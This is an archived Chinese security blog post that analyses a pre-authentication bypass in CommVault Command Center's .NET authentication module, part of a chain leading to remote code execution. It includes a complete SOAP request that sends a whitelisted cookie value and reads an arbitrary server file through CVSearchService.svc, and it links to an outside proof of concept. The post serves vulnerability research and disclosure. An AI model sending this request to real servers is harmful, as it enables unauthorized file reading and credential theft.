---
title: CommVault Command Center Pre-Auth Rce | Y4er
author: Y4er
blog_name: Y4er's Blog
blog_url: https://y4er.com/
source_url: https://y4er.com/posts/commvault-command-center-pre-auth-rce
published_at: '2021-11-25'
archived_at: '2026-12-29'
category: 01-web-security
tags:
- RCE
- Java
- .NET
summary: CommVault这玩意是两种语言(.net和java)开发的，两掺挺有意思。
license: 版权归原作者所有
content_hash: sha256:5356e04298809ae0491e2075aedc8bfde60900dfa5840096b687d367adb292f5
---

> **原文标题**：CommVault Command Center Pre-Auth Rce | Y4er
> **作者 / 博客**：Y4er（[Y4er's Blog](https://y4er.com/)）
> **原文链接**：<https://y4er.com/posts/commvault-command-center-pre-auth-rce>
> **发布日期**：2021-11-25 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

[← 全部文章](/posts/)

[代码审计](/categories/%E4%BB%A3%E7%A0%81%E5%AE%A1%E8%AE%A1/)

# CommVault Command Center Pre-Auth Rce

CommVault这玩意是两种语言(.net和java)开发的，两掺挺有意思。

Y4er2021年11月25日2 分钟阅读

[#RCE](/tags/RCE/)[#Java](/tags/Java/)[#.NET](/tags/.NET/)

文章目录

[搭环境](#搭环境)[分析](#分析)[修复](#修复)[后半段](#后半段)

CommVault这玩意是两种语言(.net和java)开发的，两掺挺有意思。

## 搭环境

[下载链接](https://cloud.commvault.com/webconsole/softwarestore/#!/130/656/18260)

安装会自动更新 恶心坏了 只能在更新打补丁前先把dll拷出来然后再覆盖进去。

## 分析

整个流程就是从一个权限绕过到文件读取，然后读用户密码拿到token，(java)最后通过api执行命令。只分析前半段，因为后半段java的源码被自动更新覆盖了，复现不了。

查看iis配置发现在81端口开放了多个虚拟目录，其中一个映射到了`C:\Program Files\Commvault\ContentStore\CVSearchService`

![image.png](./images/01.webp)

查看web.config中，使用`CVInfoMgmtService.CVAuthHttpModule`module来做权限校验。

![image.png](./images/02.webp)

CVAuthHttpModule类的Init中注册了几个事件OnEnter

![image.png](./images/03.png)

在OnEnter中根据this.reject布尔值来判断是否拒绝访问，我们需要构造this.reject=false

![image.png](./images/04.png)

向上回溯

![image.png](./images/05.png)

this.reject在此处根据三个条件判断

1. text!=null
2. !flag3 ==true
3. NonSecureOperations.canByPassCheck(text) == true

text值取自CVAuthHttpModule.readHeader()

![image.png](./images/06.png)

跟进发现是从cookie中取

![image.png](./images/07.png)

那么第一个条件随便满足，然后看`NonSecureOperations.canByPassCheck(text) == true`

![image.png](./images/08.png)

canByPassCheck()先对传入参数解码，然后判断自身list中是否存在，如果存在极为true，而encodePass()函数就是base64解码而已

![image.png](./images/09.webp)

那么第三个条件满足，看第二个条件`!flag3 ==true`

flag3变量取自`bool flag3 = this.IsRestWebService();`

![image.png](./images/10.png)

获取当前uri判断是否以CVWEBSERVICE.SVC结尾，那么我们可以用CVSearchService.svc。所以这里就有了一个权限绕过，可以访问CVSearchService.svc下的服务。

![image.png](./images/11.webp)

这有个文件读取。请求包如下

```
POST /SearchSvc/CVSearchService.svc HTTP/1.1
Host: 192.168.137.173:81
cookie: DataService.PopulateData
Connection: close
Content-Type: text/xml
soapaction: http://tempuri.org/ICVSearchSvc/downLoadFile
Content-Length: 338

<soapenv:Envelope xmlns:soapenv="http://schemas.xmlsoap.org/soap/envelope/" xmlns:tem="http://tempuri.org/">
   <soapenv:Header/>
   <soapenv:Body>
      <tem:downLoadFile>
         <tem:path>c:/Program Files/Commvault/ContentStore/Log Files/WebServer.log</tem:path>
      </tem:downLoadFile>
   </soapenv:Body>
</soapenv:Envelope>
```

![image.png](./images/12.webp)

nuclei已经有pr提交了 <https://github.com/projectdiscovery/nuclei-templates/pull/3182/files>

## 修复

![image.png](./images/13.webp)

## 后半段

1. <https://srcincite.io/blog/2021/11/22/unlocking-the-vault.html>
2. <https://srcincite.io/pocs/cve-2021-%7B34993,34996%7D.py.txt>

**文笔垃圾，措辞轻浮，内容浅显，操作生疏。不足之处欢迎大师傅们指点和纠正，感激不尽。**

[← 上一篇**CVE-2021-21234 Spring Boot Actuator Logview Directory Traversal**](/posts/cve-2021-21234-spring-boot-actuator-logview-directory-traversal/)

[下一篇 →**Apache Storm两个未授权CVE**](/posts/apache-storm-two-cve/)

Continue reading

## 相关文章

[代码审计](/categories/%E4%BB%A3%E7%A0%81%E5%AE%A1%E8%AE%A1/)2023年6月8日4 分钟阅读

## [VMware VRealize Network Insight 命令注入和目录穿越及补丁绕过](/posts/vmware-vrealize-network-insight-command-inject-and-directory-traversal/)

本文分为两部分，前半部分主要是对VMSA-2022-0031的分析，后半部分是我挖的补丁绕过，官方公告是VMSA-2023-0012。

[#vRNI](/tags/vRNI/)[#Java](/tags/Java/)[#RCE](/tags/RCE/)

[→](/posts/vmware-vrealize-network-insight-command-inject-and-directory-traversal/)

[代码审计](/categories/%E4%BB%A3%E7%A0%81%E5%AE%A1%E8%AE%A1/)2023年6月8日4 分钟阅读

## [Nacos Hessian 反序列化 RCE](/posts/nacos-hessian-rce/)

漏洞概述 由于7848端口采用hessian协议传输数据，反序列化未设置白名单导致存在RCE漏洞。

[#nacos](/tags/nacos/)[#Java](/tags/Java/)[#RCE](/tags/RCE/)

[→](/posts/nacos-hessian-rce/)

[代码审计](/categories/%E4%BB%A3%E7%A0%81%E5%AE%A1%E8%AE%A1/)2023年4月24日13 分钟阅读

## [MessagePack-CSharp Typeless Mode Deserialization RCE](/posts/messagepack-csharp-typeless-mode-deserialization-rce/)

MessagePack-CSharp库对于动态类型的处理采用的是Typeless模式，对应的Resolver是TypelessContractlessStandardResolver。

[#RCE](/tags/RCE/)[#.NET](/tags/.NET/)[#MessagePack](/tags/MessagePack/)

[→](/posts/messagepack-csharp-typeless-mode-deserialization-rce/)
